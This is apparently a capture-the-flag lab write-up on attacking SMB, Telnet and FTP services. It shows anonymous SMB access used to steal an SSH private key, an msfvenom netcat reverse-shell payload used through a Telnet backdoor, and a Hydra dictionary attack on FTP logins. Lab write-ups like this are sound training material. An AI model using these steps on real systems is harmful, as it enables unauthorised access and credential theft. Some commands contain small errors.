# What's SMB?
SMB (Server Message Block) is a client-server communication protocol used for sharing access to files, printers, serial ports and other resources on a network. It can also carry transaction protocols for interprocess communication.

It was originally created in the 1980s by a group at IBM. Since then, it has evolved to meet network requierements over the years, and it is now mainly used for file-sharing tasks.

# What's Telnet?
Telnet is a client-server protocol that allows a user to remotely access and control another computer over the Internet or local area network (LAN). It enables a user to establish a connection to a remote system and perform tasks as if they were sitting in front of that computer. It uses TCP as its underlying transport protocol.
# What's FTP?
FTP (File Transfer Protocol) is a standard network protocol used for the transfer of files from one host to another over a TCP-based network, such as the Internet.
# Enumerating SMB
Enumeration is the process of gathering relevant information on a target to find potential vulnerabilities that we can explode.
First, we'll try scanning ports in order to see what the structure of the target looks like.

For this, we'll use the Nmap tool (nmap 10.67.128.91), which returns three open ports (22, 139, and 445). 
Now we can Enum4Linux (tool used to enumerate SMB shares), after wich we recieve the following information:

```
-Workgroup name: WORKGROUP

-Machine name: POLOS

-OS version: 6.1 
```
We can also find a sharename called profiles wich we will be using later

# Exploiting SMB
There are many ways an attacker can execute external code due to vulnerabilities or misconfigurations on a machine, but in this case, we will focus on how we can exploit SMB services through anonymous access.
For this we'll use smbclient.

```
Syntax: smbclient //[IP]/[SHARE] -U [USERNAME] -p [PORT]
```

In this case, we will explode the sharename we found in the enumeration step. We will test whether anonymous access is properly configured for access with the default port.

```
smbclient //10.67.128.91/profile -U Anonymous -p 445
```

Due to missconfiguration we can access to the computer. We can now use the ls command to check what files we can find.

```
-Working From Home Information.txt
```

We can also find the .ssh directory wich we can deduct has been configured so he can work from home

First, we'll download the .txt file we found and check what's inside

```
get "Working From Home information.txt"
```

```
cat Working\From\home\Information.txt
```

By reading this archive, we find that the owner of the computer is John Cactus. Next, we will check de .ssh directory.

```
cd .ssh
```

```
ls
```

Download the private key

```
get id_rsa
```

If we try to use it it wont work because of the permissions. To fix this we have to use the chmod command

```
chmod 600 id_rsa
```

Now we can connect to his work station using his private key.

``` 
ssh -i id_rsa cactus@10.67.128.91
```

Now we can use the ls command and find a file called ```smb.txt```. If we use the cat command with this file we'll get the flag for this exercise.

```
THM{smb_is_fun_eh?}
```
# Enumerating Telnet
We'll start by doing a nmap scan
```
nmap  10.67.181.18
```
We don't find any open port so we'll try again but this time adding the -p- flag. The -p- flag indicated that it has to do a full nmap scan, that's because the standard nmap scan only scans the 1000 most common ports so it's possible that it wont find an open port if it's configured on a not-common port.
```
nmap -p- 10.67.181.18
```
We find an open port (8012)
# Exploting Telnet
We can connect to the open port using ```telnet 10.67.181.18 8012```

If we connect to this port we'll get ```SKIDY'S BACKDOOR```. So we can say that this port, since it doesn't appear on a standar port scan and with the banner that it shows, is a backdoor and the owner is someone named Skidy

If we try to execute some typical commands nothing will happen, so we'll start a tcpdump so we can capture ICMP traffic.
```
sudo tcpdump ip proto \\icmp -i ens5
```
Now, we send a ping throught the telnet session to see if we're able to execute system commands.
```
ping 10.67.181.18 -c 1
```
Now, we'll use the following command:
```
msfvenom -p cmd/unix/reverse_netcat lhost=[local tun0 ip] lport=4444 R
```
This will generate a reverse shell payload using msfvenom and will also generate and encode a netcat reverse shell.

Now we start a netcat listener, so we use ```nc -lvnp 4444```

Finally, we can use the ```ls``` and ```cat``` command to read the flag and we get ```THM{y0u_g0t_th3_t3ln3t_fl4g}```
# Enumerating FTP
First, we'll use nmap to scan for open ports
```
nmap 10.64.179.23
```
Wich gives us 3 open ports but we'll only focus on port 21 wich is commonly associated with FTP services
Now we'll do:
```
ftp 10.64.179.23
```
If we login with anonymous credentials we can actually access to it due to missconfiguration.
Now, we can use the ls command
```
ls
```
We find a file named ```PUBLIC_NOTICE.txt``` wich gives us information about the owner of the computer, ```mike```
# Exploting FTP
We will be using Hydra since it's very usefull for cracking passwords with rapid dictionary attacks. The syntaxt for the command we're going to use to find the passwords is:
```
hydra -t 4 -l dale -P /usr/share/wordlists/rockyou.txt -vV 10.10.10.6 ftp
```
Thanks to hydra, now we know that his password was ```password```

Now we can login into his computer with his username and password

```
ftp 10.64.179.23
```
If we use the  ```ls``` command we can find an archive called ```ftp.txt```, and if we use the ```cat``` command with the archive we get the flag
```
THM{y0u_g0t_th3_ftp_fl4g}
```
